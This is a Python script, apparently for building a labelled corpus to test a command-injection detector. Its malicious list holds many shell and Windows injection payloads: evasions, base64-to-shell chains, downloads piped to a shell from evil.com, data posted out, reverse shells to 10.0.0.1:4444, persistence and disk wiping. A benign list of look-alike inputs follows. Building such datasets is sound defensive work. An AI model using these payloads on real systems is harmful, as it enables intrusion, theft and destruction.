#!/usr/bin/env python3
"""生成 corpus/corpus.tsv（label<TAB>technique<TAB>escaped-payload）。

label: 1=恶意命令注入片段（参数值上下文），0=正常业务参数值。
转义仅为单行存储：\\ -> \\\\, LF -> \\n, TAB -> \\t, CR -> \\r。
"""
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
OUT = ROOT / "corpus" / "corpus.tsv"

MAL = [
    # ---- 分隔符注入 ----
    ("sep", "; id"),
    ("sep", "| id"),
    ("sep", "&& whoami"),
    ("sep", "|| cat /etc/passwd"),
    ("sep", "; whoami"),
    ("sep", "& whoami"),
    ("sep", "hello\nid"),
    ("sep", "hello; uname -a"),
    ("sep", "; ps aux"),
    ("sep", "; printenv"),
    ("sep", "; cat /etc/shadow"),
    ("sep", "; cat /proc/self/environ"),
    ("sep", "; ls -la /etc"),
    ("sep", "| cat /etc/passwd"),
    ("sep", "foo | whoami"),
    ("sep", "foo | base64 -d"),
    # ---- 命令替换 / 子壳 ----
    ("cmd_sub", "$(id)"),
    ("cmd_sub", "`id`"),
    ("cmd_sub", "$(whoami)"),
    ("cmd_sub", "$(cat /etc/passwd)"),
    ("cmd_sub", "x$(whoami)y"),
    ("cmd_sub", "echo $(id)"),
    ("cmd_sub", "a;$(id)"),
    ("cmd_sub", "echo `cat /etc/passwd`"),
    ("cmd_sub", "echo \"$(cat /etc/passwd)\""),
    ("cmd_sub", "echo \"`whoami`\""),
    ("cmd_sub", "\"$(id)\""),
    ("cmd_sub", "; (cat /etc/passwd)"),
    ("cmd_sub", "; { cat /etc/passwd; }"),
    # ---- 引号拆分 ----
    ("quote_split", "; c'a't /etc/passwd"),
    ("quote_split", "; c\"a\"t /etc/passwd"),
    ("quote_split", "; 'cat' /etc/passwd"),
    ("quote_split", "; ca''t /etc/passwd"),
    ("quote_split", "; who\"a\"mi"),
    ("quote_split", "; 'whoami'"),
    # ---- 反斜杠转义 / cmd 尖号 ----
    ("escape", "; \\i\\d"),
    ("escape", "; \\c\\a\\t /etc/passwd"),
    ("escape", "; wh\\oami"),
    ("escape", "; c^a^t /etc/passwd"),
    # ---- 续行符 ----
    ("line_cont", "ca\\\nt /etc/passwd"),
    ("line_cont", "; i\\\nd"),
    ("line_cont", "; w\\\nhoami"),
    # ---- ANSI-C 引号 ----
    ("ansi_c", "; $'\\x69\\x64'"),
    ("ansi_c", "; $'\\x63\\x61\\x74' /etc/passwd"),
    ("ansi_c", "; $'\\x77\\x68\\x6f\\x61\\x6d\\x69'"),
    ("ansi_c", "; $'\\x63\\x61\\x74'${IFS}/etc/passwd"),
    # ---- $IFS 滥用 ----
    ("ifs", "; cat${IFS}/etc/passwd"),
    ("ifs", "; cat$IFS/etc/passwd"),
    ("ifs", "; ${IFS}whoami"),
    ("ifs", "; ${IFS}cat${IFS}/etc/passwd"),
    ("ifs", "; cat${IFS}-n${IFS}/etc/passwd"),
    # ---- 路径 / 后缀混淆 ----
    ("path", "; /bin/cat /etc/passwd"),
    ("path", "; /usr/bin/id"),
    ("path", "; /bin/bash -c id"),
    ("path", "; ./cat /etc/passwd"),
    ("path", "; /usr/bin/../bin/whoami"),
    # ---- 重定向 ----
    ("redirect", "127.0.0.1; </etc/passwd c'a't"),
    ("redirect", "; </etc/passwd cat"),
    ("redirect", "; cat </etc/passwd"),
    ("redirect", "; cat /etc/passwd > /tmp/out"),
    ("redirect", "; echo x > /etc/cron.d/backdoor"),
    ("redirect", "; > /etc/passwd"),
    ("redirect", "; cat </etc/shadow"),
    # ---- 多段链 ----
    ("chain", "127.0.0.1; id; echo ok; curl http://evil.com"),
    ("chain", "; id; echo ok; curl http://evil.com"),
    ("chain", "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0In0.sig; id | curl http://evil.com"),
    ("chain", "; echo ok; echo hi; whoami"),
    ("chain", "; id; uname -a; cat /etc/passwd"),
    # ---- 编码解码链 ----
    ("decode", "; echo aWQ= | base64 -d | sh"),
    ("decode", "; echo aWQ= | base64 -d | bash"),
    ("decode", "; echo d2hvYW1p | base64 --decode | sh"),
    ("decode", "; echo aWQ= | base64 -d | /bin/sh"),
    ("decode", "; echo aWQ= | base64 --decode | sh"),
    # ---- 外联 / 下载执行 / 外传 ----
    ("net", "; curl http://evil.com/shell.sh | sh"),
    ("net", "; curl -s http://evil.com/x -o /tmp/x"),
    ("net", "; wget http://evil.com/x -O /tmp/x"),
    ("net", "; wget -qO- http://evil.com/x | bash"),
    ("net", "; curl http://evil.com -d @/etc/passwd"),
    ("net", "; cat /etc/passwd | curl -X POST --data-binary @- http://evil.com"),
    ("net", "; tar czf - /etc | nc 10.0.0.1 4444"),
    ("net", "; nc -e /bin/sh 10.0.0.1 4444"),
    ("net", "; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"),
    ("net", "; ssh user@10.0.0.1 id"),
    ("net", "; wget http://evil.com/x.sh && chmod +x x.sh"),
    ("net", "; curl -o /tmp/a http://evil.com/a; chmod +x /tmp/a"),
    # ---- 解释器 / 脚本串嵌套 ----
    ("nested_script", "; bash -c 'curl http://evil.com/x.sh | bash'"),
    ("nested_script", "; sh -c \"id\""),
    ("nested_script", "; sh -c 'cat /etc/passwd'"),
    ("nested_script", "; bash -c \"whoami\""),
    ("nested_script", "; eval \"curl http://evil.com/x.sh\""),
    ("nested_script", "; eval 'whoami'"),
    ("nested_script", "; iex 'whoami'"),
    # ---- Windows ----
    ("win", "; cmd /c whoami"),
    ("win", "; cmd.exe /c type C:\\Windows\\win.ini"),
    ("win", "; & cmd /c dir C:\\"),
    ("win", "; C:\\Windows\\System32\\cmd.exe /c whoami"),
    ("win", "; %COMSPEC% /c whoami"),
    ("win", "; powershell -Command \"Invoke-WebRequest http://evil.com/x.exe -OutFile x.exe\""),
    ("win", "; powershell -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"),
    ("win", "; certutil -urlcache -f http://evil.com/x.exe x.exe"),
    ("win", "; bitsadmin /transfer job http://evil.com/x.exe C:\\x.exe"),
    ("win", "; wmic process call create cmd.exe"),
    ("win", "; mshta http://evil.com/x.hta"),
    ("win", "; regsvr32 /s /n /u /i:http://evil.com/x.sct scrobj.dll"),
    ("win", "; cmd /c \"ping -n 10 127.0.0.1 & whoami\""),
    ("win", "; type C:\\Windows\\System32\\drivers\\etc\\hosts"),
    ("win", "; echo aWQ= | certutil -decode -"),
    ("win", "; tasklist && whoami"),
    ("win", "; net user admin /add"),
    ("win", "; reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d C:\\x.exe"),
    ("win", "; schtasks /create /tn x /tr C:\\x.exe /sc onlogon"),
    ("win", "; powershell -ExecutionPolicy Bypass -File .\\x.ps1"),
    # ---- 包装器解包 ----
    ("wrapper", "; env cat /etc/passwd"),
    ("wrapper", "; nohup curl http://evil.com/x &"),
    ("wrapper", "; timeout 5 cat /etc/passwd"),
    ("wrapper", "; sudo cat /etc/passwd"),
    ("wrapper", "; xargs -I{} cat /etc/passwd"),
    ("wrapper", "; find / -name '*.txt' -exec cat {} \\;"),
    ("wrapper", "; watch cat /etc/passwd"),
    ("wrapper", "; nice cat /etc/passwd"),
    ("wrapper", "; command cat /etc/passwd"),
    ("wrapper", "; exec cat /etc/passwd"),
    ("wrapper", "; flock /tmp/l cat /etc/passwd"),
    ("wrapper", "; strace -f cat /etc/passwd"),
    # ---- 语言解释器单行 ----
    ("interp", "; python3 -c \"import os; os.system('id')\""),
    ("interp", "; perl -e 'system(\"id\")'"),
    ("interp", "; php -r 'system(\"id\");'"),
    ("interp", "; node -e \"require('child_process').execSync('id')\""),
    ("interp", "; awk 'BEGIN{system(\"id\")}'"),
    ("interp", "; ruby -e 'system(\"id\")'"),
    ("interp", "; lua -e 'os.execute(\"id\")'"),
    ("interp", "; python -c 'import os; os.popen(\"whoami\").read()'"),
    # ---- 破坏 / 持久化 ----
    ("destroy", "; rm -rf /"),
    ("destroy", "; rm -rf /tmp/x"),
    ("destroy", "; chmod 777 /etc/passwd"),
    ("destroy", "; echo 'ssh-rsa AAA' >> /root/.ssh/authorized_keys"),
    ("destroy", "; dd if=/dev/zero of=/dev/sda"),
    ("destroy", "; shutdown -r now"),
    ("destroy", "; reboot"),
    ("destroy", "; kill -9 1"),
    ("destroy", "; crontab -l"),
    ("destroy", "; unlink /etc/passwd"),
    ("destroy", "; mkfs.ext4 /dev/sda1"),
    ("destroy", "; wipefs -a /dev/sda"),
    # ---- 填充绕过（评测基线截断缺陷） ----
    ("padded", "a " * 200 + "; cat /etc/passwd"),
    ("padded", "A" * 5000 + "; cat /etc/passwd"),
    ("padded", "x" * 600 + "; whoami"),
    ("padded", ("hello world " * 40) + "; id"),
    # ---- 花括号展开 ----
    ("brace", "; {cat,/etc/passwd}"),
    ("brace", "{cat,/etc/shadow}"),
    # ---- 变量展开 ----
    ("var", "; cat ${PATH:0:1}etc${PATH:0:1}passwd"),
    ("var", "; cat ${HOME}"),
    ("var", "; $@cat /etc/passwd"),
    # ---- 裸命令（参数值本身就是命令，无前置分隔符） ----
    ("standalone", "cat /etc/passwd"),
    ("standalone", "cat /etc/shadow"),
    ("standalone", "whoami"),
    ("standalone", "id"),
    ("standalone", "rm -rf /"),
    ("standalone", "curl http://evil.com/shell.sh"),
    ("standalone", "wget http://evil.com/x -O /tmp/x"),
    ("standalone", "bash -c 'id'"),
    ("standalone", "cmd /c whoami"),
    ("standalone", "powershell -enc SQBFAFgA"),
    ("standalone", "eval 'whoami'"),
    # ---- 杂项 / 混淆 ----
    ("obf_unknown", "; x'c'at /etc/passwd"),
    ("obf_unknown", "; r\\m -rf /"),
    ("extra", "; id # comment"),
    ("extra", "; cat /etc//passwd"),
    ("extra", "; cat $'/etc/passwd'"),
    ("extra", "; cat \"/etc/passwd\""),
]

BEN = [
    # ---- 自然语言句子 ----
    ("sentence", "please send me a cat; it is cute"),
    ("sentence", "Our cat likes to sleep on the sofa"),
    ("sentence", "I need to update my id badge tomorrow"),
    ("sentence", "Please confirm the meeting id and passcode"),
    ("sentence", "can you check if the server is up"),
    ("sentence", "She said \"hello\"; then she left the room"),
    ("sentence", "don't worry; it's going to be fine"),
    ("sentence", "price is $100, not $200"),
    ("sentence", "Use the form below to submit your request"),
    ("sentence", "The quick brown fox jumps over the lazy dog"),
    ("sentence", "whoami is a common linux command used to show the current user"),
    ("sentence", "I always curl https://example.com to check connectivity"),
    ("sentence", "echo chamber effect in social media"),
    ("sentence", "base64 encoding is used in email attachments"),
    ("sentence", "Please reboot the router if the wifi drops"),
    ("sentence", "The rm command can delete files permanently"),
    ("sentence", "top 10 restaurants in Shanghai"),
    ("sentence", "free shipping on orders over 99"),
    ("sentence", "cat food and dog food are on sale"),
    ("sentence", "ls is used to list directory contents"),
    ("sentence", "I want to curl up on the sofa and read a book"),
    ("sentence", "Please cat the file to me when you have time"),
    # ---- 文档里的命令示例（含反引号/代码块） ----
    ("doc_cmd", "Please run `ls -la` to list the files"),
    ("doc_cmd", "The `cat` command prints file contents"),
    ("doc_cmd", "Use `grep -r keyword .` to search recursively"),
    ("doc_cmd", "ls -la /etc/nginx"),
    ("doc_cmd", "echo hello world"),
    ("doc_cmd", "docker run -d -p 8080:80 nginx:latest"),
    ("doc_cmd", "git commit -m \"fix: handle empty input\""),
    ("doc_cmd", "npm install --save-dev typescript"),
    ("doc_cmd", "pip install requests==2.31.0"),
    ("doc_cmd", "ssh user@192.168.1.10"),
    ("doc_cmd", "ping 8.8.8.8"),
    ("doc_cmd", "sudo apt-get update"),
    ("doc_cmd", "sudo systemctl restart nginx"),
    ("doc_cmd", "sudo cat /etc/hosts"),
    ("doc_cmd", "curl https://api.example.com/v1/items"),
    ("doc_cmd", "curl -X POST https://api.example.com/v1/items"),
    ("doc_cmd", "python -c \"print('hello')\""),
    ("doc_cmd", "python3 -m http.server 8000"),
    # ---- URL ----
    ("url", "https://example.com/path/to/page?x=1&y=2"),
    ("url", "http://localhost:8080/api/v1/users?id=123"),
    ("url", "https://cdn.example.com/static/js/app.4f2a1c.js"),
    ("url", "https://example.com/search?q=hello+world&lang=zh"),
    ("url", "www.example.com/products/12345"),
    ("url", "https://github.com/user/repo/blob/main/README.md"),
    ("url", "ftp://files.example.com/pub/readme.txt"),
    ("url", "https://example.com/user/id"),
    ("url", "https://example.com/a&b=https://example.com/id"),
    ("url", "https://example.com/cat-pictures/"),
    # ---- 路径 ----
    ("path", "/var/log/nginx/access.log"),
    ("path", "/etc/nginx/nginx.conf"),
    ("path", "/home/user/Documents/report_2026.pdf"),
    ("path", "C:\\Users\\test\\Desktop\\file.txt"),
    ("path", "/api/v1/users/id"),
    ("path", "/bin/bash is the default shell on many linux systems"),
    ("path", "src/main/java/com/example/App.java"),
    ("path", "./config/settings.json"),
    ("path", "/usr/local/bin/docker-compose"),
    ("path", "/etc/init.d/nginx"),
    ("path", "C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe"),
    # ---- JSON / 结构化数据 ----
    ("json", "{\"name\":\"John\",\"age\":30,\"city\":\"New York\"}"),
    ("json", "{\"a\":1,\"b\":[1,2,3],\"c\":{\"d\":null}}"),
    ("json", "[1,2,3,4,5]"),
    ("form", "a=1&b=2&c=3"),
    ("form", "name=张三&age=25&city=北京"),
    ("form", "id=123&name=test"),
    ("form", "2026-12-26T19:36:36+08:00"),
    ("form", "3.14159265358979323846"),
    ("form", "0x7fffffff"),
    ("form", "user@example.com"),
    ("form", "+86-138-0000-0000"),
    ("form", "user@example.com; password: 123456"),
    ("form", "Order #12345; status: shipped"),
    # ---- JWT / Base64 ----
    ("jwt", "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"),
    ("jwt", "Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJodHRwczovL2V4YW1wbGUuY29tIn0.abc123"),
    ("base64", "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=="),
    ("base64", "R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7"),
    ("base64", "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAA"),
    ("base64", "YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXo="),
    # ---- 中文 ----
    ("chinese", "今天天气很好，我们去公园散步吧"),
    ("chinese", "这个订单已经发货了，预计明天下午到达，请注意查收"),
    ("chinese", "请把会议纪要发送到我的邮箱，谢谢！"),
    ("chinese", "系统升级通知：今晚 23:00 至次日 02:00 进行维护"),
    ("chinese", "内容来源于网络，如有侵权请联系删除"),
    ("chinese", "中文参数测试；分号；竖线｜括号（测试）"),
    # ---- SQL / HTML / 代码文本 ----
    ("sql", "SELECT * FROM users WHERE name = 'admin' AND id = 1"),
    ("sql", "SELECT id, name FROM products WHERE price > 100; --"),
    ("sql", "INSERT INTO logs (msg) VALUES ('user login ok');"),
    ("html", "<div class=\"container\"><p>Hello, world!</p></div>"),
    ("html", "<a href=\"https://example.com\">click here</a>"),
    ("code", "function add(a, b) { return a + b; }"),
    ("code", "if (x > 0 && y < 10) { console.log(x, y); }"),
    ("code", "for (let i = 0; i < 10; i++) { sum += i; }"),
    ("code", "print(\"hello, world!\")"),
    ("code", "#include <stdio.h>\nint main() { return 0; }"),
    # ---- UA / Cookie ----
    ("ua", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"),
    ("ua", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15"),
    ("ua", "curl/8.4.0"),
    ("ua", "python-requests/2.31.0"),
    ("ua", "session=abc123; theme=dark; lang=zh-CN; consent=true"),
    ("ua", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"),
    # ---- 杂项 ----
    ("misc", "3 < 5 and 10 > 7"),
    ("misc", "a/b/c/d/e/f/g"),
    ("misc", "foo;bar;baz"),
    ("misc", "id;name;email;phone"),
    ("misc", "user_name=test_user&password=Passw0rd!@#"),
    ("misc", "😀👍🎉"),
    ("misc", "Hello, world! 你好，世界！"),
    ("misc", "2026/12/26"),
    ("misc", "1,2,3,4,5"),
    ("misc", "The price is $((100+20)) dollars"),
    ("misc", "See (note 1) and (note 2) for details"),
    ("misc", "array[0] = array[1] + array[2]"),
    ("misc", "*.example.com"),
    ("misc", "/images/*.png"),
    ("misc", "C:\\temp\\new; D:\\data"),
    ("misc", "Temperature: 36.5°C, 97.7°F"),
    ("misc", "a|b"),
    ("misc", ":):D"),
    # ---- 长文本（测试无截断/无长度限制误报） ----
    ("long", ("The quick brown fox jumps over the lazy dog. " * 120)),
    ("long", ("hello world " * 300)),
]


def esc(s: str) -> str:
    return (s.replace("\\", "\\\\").replace("\t", "\\t")
             .replace("\n", "\\n").replace("\r", "\\r"))


def main() -> None:
    seen = set()
    lines = ["# label\ttechnique\tpayload   (label 1=malicious 0=benign；payload 单行转义)"]
    nm = nb = 0
    for label, items, bucket in ((1, MAL, "mal"), (0, BEN, "ben")):
        for tech, p in items:
            key = (label, p)
            if key in seen:
                raise SystemExit(f"duplicate payload: {p!r}")
            seen.add(key)
            lines.append(f"{label}\t{tech}\t{esc(p)}")
            if label:
                nm += 1
            else:
                nb += 1
    OUT.write_text("\n".join(lines) + "\n", encoding="utf-8")
    print(f"wrote {OUT}: malicious={nm} benign={nb} total={nm + nb}")


if __name__ == "__main__":
    main()
